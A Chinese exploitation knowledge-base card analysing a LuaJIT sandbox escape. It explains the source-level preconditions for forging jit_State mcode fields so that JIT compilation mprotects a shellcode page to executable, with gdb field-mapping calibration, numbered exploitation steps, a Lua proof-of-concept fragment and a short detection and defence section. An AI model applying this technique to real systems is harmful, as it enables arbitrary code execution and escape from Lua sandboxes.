---
id: binary-pwn-sandbox-escape-luajit-mcode-mprotect-trigger-preconditions
title: LuaJIT jit_State mcode mprotect 触发条件与字段映射校准：mcarea 非零、mcbot≥mctop 逼出 asm_mclimit、mcprot≠prot、szallmcarea 防撞 maxmcode
type: scenario
domain: binary
path: binary/pwn/sandbox-escape
technique: luajit-jit-state-mcode-mprotect-trigger-preconditions-field-map
tags:
- pwn
- sandbox-escape
- luajit
- jit
- mprotect
- mcode
- jit-state
- precondition
- debugging
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-19'
updated: '2026-12-19'
verification:
  verified_by: V1389
  verified_at: '2026-12-19T17:26:59+08:00'
  notes: 已对照原文及12张图核对：lj_mcode_abort/mcode_protect/lj_mcode_limiterr 前置条件、asm_exitstub_gen 判定、gdb 哨兵 mctab[0..4] 字段映射、两次 mprotect backtrace（prot=3/5）、修正后的 mctab 参数与定次循环、Hello World 输出均与原文一致；无 URL/文章ID/赛事名泄漏；无 CVE、未设 affected_versions（LuaJIT 2.1.0-beta1 为环境版本）；与同 gadget 另一卡并列保留并互链（本卡为源码级触发条件与字段映射校准，另卡为目标构建偏移与公开 exp 细节）。
url: /docs/binary/pwn/sandbox-escape/binary-pwn-sandbox-escape-luajit-mcode-mprotect-trigger-preconditions/
draft: false
kb_aliases:
- LuaJIT mcode mprotect 触发条件
- lj_mcode_abort 需要 mcarea 非零
- asm_exitstub_gen asm_mclimit 链
- LuaJIT jit_State 字段映射 gdb 校准
- mctab 索引错位
---

## 一句话结论

用任意写伪造 LuaJIT `jit_State` 的 mcode 字段、想借 JIT 编译让 `mcode_protect` 把 shellcode 页 mprotect 成 RX 时，必须同时满足源码里的四个条件：`J->mcarea != 0`（`lj_mcode_abort` 的 `if (J->mcarea)`；公开七行片段 `mctab[0]=0` 在这套字段映射下恰好把 mcarea 置 0，于是完全不触发）、`mcbot + (2+2)*EXITSTUBS_PER_GROUP + 8 + 5 >= mctop`（把 mctop/mcbot 设成同一值逼出 `asm_exitstub_gen → asm_mclimit → lj_mcode_limiterr → lj_mcode_abort → mcode_protect(MCPROT_RUN=5)`）、`J->mcprot != prot`（mcprot 保持 0）、`J->szallmcarea + sizemcode <= maxmcode`（否则走 `mcode_allocarea`/free，在 Zircon 下变成无效内存错）；字段映射要按目标构建校准（该构建 gdb 哨兵实测 `mctab[0..4]` → mcarea/mctop/mcbot/szmcarea/szallmcarea）。

## 原理

- **两条 mprotect 路径**：在 mprotect 下断点，能跑通的 exp 会命中两次：
  - `prot=0x3`（MCPROT_RW）：`lj_mcode_reserve → mcode_protect(J, 3)`，即 `lj_asm_trace` 为新 mcode 区分配时的 RW 保护；
  - `prot=0x5`（MCPROT_RUN = PROT_READ|PROT_EXEC）：`asm_setup_target → asm_exitstub_setup → asm_exitstub_gen → asm_mclimit → lj_mcode_limiterr → lj_mcode_abort → mcode_protect(J, 5)`。只有第二次会用伪造的 `J->mcarea`/`J->szmcarea` 去 mprotect，是让 shellcode 页变 RX 的关键。
- **JIT 状态机**：触发失败的 exp 停在 RECORD；能触发的路径是 START→RECORD…→END→ASM→(ERR)→ASM，核心在 ASM。ASM 生成 exit stub 时执行：
  ```c
  MCode *mxp = as->mcbot;
  if (mxp + (2+2)*EXITSTUBS_PER_GROUP+8+5 >= as->mctop)
    asm_mclimit(as);   /* → lj_mcode_limiterr(J, need) → lj_mcode_abort(J) */
  ```
  只要 `mcbot >= mctop` 就必进 `asm_mclimit`。
- **lj_mcode_abort 的前置**：
  ```c
  void lj_mcode_abort(jit_State *J) {
    if (J->mcarea)
      mcode_protect(J, MCPROT_RUN);
  }
  ```
  `mcarea` 为 0 时直接跳过，不会出现 prot=5 的 mprotect。
- **mcode_protect 的前置与参数**：
  ```c
  static void mcode_protect(jit_State *J, int prot) {
    if (J->mcprot != prot) {
      if (LJ_UNLIKELY(mcode_setprot(J->mcarea, J->szmcarea, prot)))
        mcode_protfail(J);
      J->mcprot = prot;
    }
  }
  ```
  `mcprot` 必须 != 5（默认为 0），mprotect 的地址与长度就是 `mcarea` 与 `szmcarea`。
- **lj_mcode_limiterr 的后置检查**：
  ```c
  if ((size_t)need > sizemcode) lj_trace_err(J, LJ_TRERR_MCODEOV);
  if (J->szallmcarea + sizemcode > maxmcode) lj_trace_err(J, LJ_TRERR_MCODEAL);
  mcode_allocarea(J);
  lj_trace_err(J, LJ_TRERR_MCODELM);
  ```
  `szallmcarea` 设太大撞上 `maxmcode` 会走 mcode_allocarea/free 处理伪造区，在 Zircon 上表现为无效内存错误，即使 mprotect 过也回不到 Lua 继续执行（必须正常返回 Lua 才能调用伪 GCfuncC 跳 shellcode）。所以 `szallmcarea` 要设小（0x1000）、`szmcarea` 改小到合理值（0x8000，而非错位的 asaddr）。
- **字段映射（gdb 哨兵）**：把 mctab[0..4] 依次写 0x1234/0x4321/0xdead/0xbeef/0x1000 后观察 jit_State：
  ```text
  mcprot = 0x0, mcarea = 0x1234, mctop = 0x4321, mcbot = 0xdead,
  szmcarea = 0xbeef, szallmcarea = 0x1000
  ```
  即该 LuaJIT 2.1.0-beta1 构建里 `mctab[0..4]` → `mcarea, mctop, mcbot, szmcarea, szallmcarea`（mcprot 不在这几个数组槽里）。不同构建/教程注释（常见写法 `[0]=mcprot, [1]=mcarea…`）会因编译配置不同而整体错位，必须按目标实测。
- **公开七行片段为何不生效**：按上面的映射，`mctab[0]=0 → mcarea=0`（跳过 lj_mcode_abort），`mctab[1]=mctab[2]=mctab[3]=asaddr → mctop=mcbot=asaddr 但 szmcarea=asaddr`（长度离谱），`mctab[4]=2^12 → szallmcarea=0x1000`。修正为 `mctab[0]=asaddr, [1]=asaddr, [2]=mctab[1], [3]=0x8000, [4]=2^12` 后本地跑通（打印 Hello World）。

## 触发条件

- 已有对 `jit_State` 的任意写（如 LuaJIT 字节码 KPRI 类型混淆原语）与任意调用；目标 LuaJIT 开启 JIT，能执行 hot loop 触发编译。
- 能定位 jit_State（如空字符串地址 + 固定偏移）。
- 目标内核允许 RW 页 mprotect 为 RX；字段布局已按目标构建校准。

## 利用步骤

1. gdb 下断 mprotect，跑能触发的 exp 看两次命中（prot=3 / prot=5）与 backtrace，确认关键路径是 `asm_exitstub_gen → asm_mclimit → lj_mcode_limiterr → lj_mcode_abort → mcode_protect(5)`。
2. 用哨兵值写 mctab[0..4] 再读回 jit_State 字段，得到本构建的映射（mcarea/mctop/mcbot/szmcarea/szallmcarea）。
3. 构造 ashellcode 字符串并 `asaddr` 页对齐；按映射写 mcarea=asaddr、mctop=mcbot=asaddr、szmcarea=0x8000、szallmcarea=0x1000（mcprot 保持 0）。
4. 用固定次数 hot loop（如 `while i < 0x1000000 do i = i + 1 end`）触发 JIT 编译；不要照抄 `while mctab[0]==0 do end`——当 [0]=mcarea 且已非零时会立刻退出，等不到 mprotect。
5. mprotect 生效后，用伪 GCfuncC（KPRI(func)，lua_CFunction=asaddr）调用进入 shellcode。

## PoC

```lua
-- 修正后的 mctab 字段设置（mctab 为 KPRI(table) 伪表，数组部分指向 jit_State 字段区）
local mcarea = mctab[1]
mctab[0] = asaddr / 2^52 / 2^1022   -- mcarea（必须非 0；公开 exp 这里是 0 导致不 mprotect）
mctab[1] = asaddr / 2^52 / 2^1022   -- mctop
mctab[2] = mctab[1]                 -- mcbot = mctop（空区间 → asm_mclimit）
mctab[3] = 0x8000 / 2^52 / 2^1022   -- szmcarea（原 asaddr 过大）
mctab[4] = 2^12 / 2^52 / 2^1022     -- szallmcarea = 0x1000
local i = 1
while i < 0x1000000 do i = i + 1 end  -- 触发 JIT → mprotect(mcarea, szmcarea, 5)

local fshellcode = ub4(low32("") + 132) .. "\0\0\0\0" .. ub4(asaddr) .. "\0\0\0\0"
fshellcode = -32760                 -- KPRI(func) 伪 GCfuncC，lua_CFunction=asaddr
fshellcode(mctab[1], mcarea)        -- 跳出执行 shellcode
```

gdb 哨兵观察：

```text
mctab[0..4] = 0x1234, 0x4321, 0xdead, 0xbeef, 0x1000
=> mcprot = 0x0, mcarea = 0x1234, mctop = 0x4321, mcbot = 0xdead,
   szmcarea = 0xbeef, szallmcarea = 0x1000
```

mprotect 第二次命中（prot=0x5）的 backtrace：

```text
mprotect()
mcode_setprot(prot=0x5)
mcode_protect(J, prot=0x5)
lj_mcode_abort(J)
lj_mcode_limiterr(J, need=0x100)
asm_mclimit(as)
asm_exitstub_gen(group, as)
asm_exitstub_setup(nexits, as)
asm_setup_target(as)
```

## 变体与关联

- 同 gadget 的另一篇（同一系列第二部分、另一构建）：[[binary-pwn-sandbox-escape-luajit-jit-state-mcode-mprotect-rx]]——那篇在目标 Zircon 构建上撞的是 `jit_State` 的 mcarea 偏移错 8 字节（Linux 0x988 vs Zircon 0x990）导致 mctab 整体错位，以及 NOP 填充被 `lj_mcode_free` 当链表 next 解引用（0x9090…）崩溃、改 0x00 填充解决；本卡是同一 gadget 的源码级触发条件分析与 Linux 构建的字段映射/gdb 哨兵校准。
- 提供任意写/任意调用原语的卡：[[binary-pwn-sandbox-escape-luajit-bytecode-kpri-tvalue-type-confusion-arb-rw-call]]。
- 变体：当 `mctab[0]` 映射到 `mcprot` 时可用 `while mctab[0]==0 do end` 轮询等 mprotect 完成；映射不同就改定次循环。`asm_exitstub_gen` 的判断只需 `mcbot >= mctop`；`szallmcarea` 设太大撞 `maxmcode` 会触发 allocarea/free。
- 边界：严格 W^X 内核拒绝 RW→RX；JIT 被禁用或无法触发 hot loop；无法定位 jit_State；字段偏移未校准。

## 检测与防御

- 内核/运行时启用严格 W^X（禁止 RW 页直接 mprotect 为 RX）；不从不可信来源 `loadstring` 字节码，断掉"先拿到任意写"的前提。
- 检测：mprotect 的参数是堆地址 + PROT_EXEC；`jit_State` 的 mcarea 指向非 mcode 区；LuaJIT 进程出现非 mcode 区的可执行页。
- 加固：对 jit_State 等关键结构做完整性校验或放入只读页。
